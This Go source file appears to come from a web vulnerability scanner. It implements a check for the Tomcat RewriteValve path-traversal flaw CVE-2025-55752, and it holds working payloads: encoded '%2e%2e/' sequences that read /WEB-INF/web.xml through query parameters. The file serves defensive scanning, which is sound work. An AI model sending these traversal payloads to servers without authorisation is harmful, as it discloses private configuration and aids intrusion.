package apps

import (
	"context"
	"net/http"
	"regexp"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(TomcatRewrite{}) }

const ruleTomcatRewrite = "app.tomcat.cve-2025-55752"

// maxRewriteDepth is the most directories the rewritten path is assumed to
// be below the application's root.
const maxRewriteDepth = 4

// webXML recognizes a deployment descriptor.
var webXML = regexp.MustCompile(`<web-app[\s>]`)

// TomcatRewrite checks Tomcat's RewriteValve for CVE-2025-55752
// (9.0.0.M11-9.0.108, 10.1.0-M1-10.1.44, 11.0.0-M1-11.0.10, and 8.5.6
// onwards): a rule that copies a query parameter into the path
// (RewriteCond %{QUERY_STRING} ^file=(.*)$, RewriteRule ^/download$
// /files/%1) normalized the rewritten path before decoding it, so "%2e%2e/"
// in the parameter became "../" after the check for dot segments, and
// /files/../WEB-INF/web.xml passed the /WEB-INF/ protection.
//
// For each query parameter of a GET request on a Java site, it reads
// /WEB-INF/web.xml that way, one to four directories up, with a trailing
// ";" (Tomcat drops a path parameter, so a suffix the rule adds, such as
// ".html", is ignored). A deployment descriptor the page doesn't otherwise
// show must come back; and the same path with plain "../" must not, as
// Tomcat normalizes that before the protection (a parameter that reads
// files any way is the application's own traversal, for
// inject.path-traversal). Only GET requests: it reads a file, changing
// nothing. Validated on 9.0.108, 10.1.44, and 11.0.10 and their fixes in
// test/labs/tomcat-rewrite.
type TomcatRewrite struct{}

func (TomcatRewrite) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.tomcat.rewrite",
		Name: "Tomcat RewriteValve WEB-INF disclosure (CVE-2025-55752)",
		Description: "On Java sites, sends \"%2e%2e/\" paths to /WEB-INF/web.xml in each query parameter and looks " +
			"for the deployment descriptor, which a RewriteValve rule copying the parameter into the path serves " +
			"on vulnerable Tomcat.",
		Phase:    engine.PhaseActive,
		Requires: []engine.Requirement{stack.Shows(stack.Language, "java")},
		// CVE-2025-55752: 8.5.6 and later 8.5, 9.0.0.M11-9.0.108,
		// 10.1.0-M1-10.1.44, 11.0.0-M1-11.0.10; 8.0 and 10.0 (end of life)
		// aren't ruled out.
		Affects:       []engine.Affected{{Product: "apache_tomcat", Versions: []string{"8.0", "8.5.6 - 9.0.108", "10.0 - 10.1.44", "11.0.0 - 11.0.10"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "tomcat", "traversal"},
		Rules:         []string{ruleTomcatRewrite},
	}
}

// withRawParam is u with the query parameter name's value replaced by raw,
// sent as written (its escapes are the payload).
func withRawParam(p inject.Point, raw string) string {
	u := *p.URL
	parts := strings.Split(u.RawQuery, "&")
	for i, kv := range parts {
		if k, _, _ := strings.Cut(kv, "="); k == p.Name {
			parts[i] = k + "=" + raw
		}
	}
	u.RawQuery = strings.Join(parts, "&")
	return u.String()
}

func (TomcatRewrite) Run(ctx context.Context, env *engine.Env) error {
	for ctx, p := range facts.EachPoint(ctx, env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		if p.Location != inject.LocQuery || p.Method != http.MethodGet || !env.AllowsPoint(p) {
			continue
		}
		if f := testRewrite(ctx, env, p); f != nil {
			env.Emit(*f)
			return nil // one is enough: the rule, not the parameter, is the flaw
		}
	}
	return nil
}

func testRewrite(ctx context.Context, env *engine.Env, p inject.Point) *finding.Finding {
	base, err := env.HTTP.Get(ctx, withRawParam(p, p.Value))
	if err != nil || webXML.Match(base.Body) {
		return nil
	}
	for depth := 1; depth <= maxRewriteDepth; depth++ {
		payload := strings.Repeat("%2e%2e/", depth) + "WEB-INF/web.xml;"
		ex, err := env.HTTP.Get(ctx, withRawParam(p, payload))
		if err != nil || ex.Response.StatusCode != http.StatusOK {
			continue
		}
		m := webXML.Find(ex.Body)
		if m == nil {
			continue
		}
		// Plain dots are normalized away before the protection: if they
		// read the file too, it's not this flaw.
		plain := strings.Repeat("../", depth) + "WEB-INF/web.xml;"
		if c, err := env.HTTP.Get(ctx, withRawParam(p, plain)); err != nil || webXML.Match(c.Body) {
			return nil
		}
		return rewriteFinding(p, ex, payload, depth, string(m))
	}
	return nil
}

func rewriteFinding(p inject.Point, ex *httpx.Exchange, payload string, depth int, highlight string) *finding.Finding {
	ev := ex.Evidence()
	ev.Payload = payload
	ev.Highlight = highlight
	ev.Data = map[string]string{
		"file":    "/WEB-INF/web.xml",
		"depth":   strconv.Itoa(depth),
		"control": "the same path with plain \"../\" was refused",
	}
	return &finding.Finding{
		RuleID:     ruleTomcatRewrite,
		Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: p.URL.String(), Method: http.MethodGet, Parameter: p.Name,
			ParameterIn: string(inject.LocQuery)},
		Evidence: ev,
	}
}
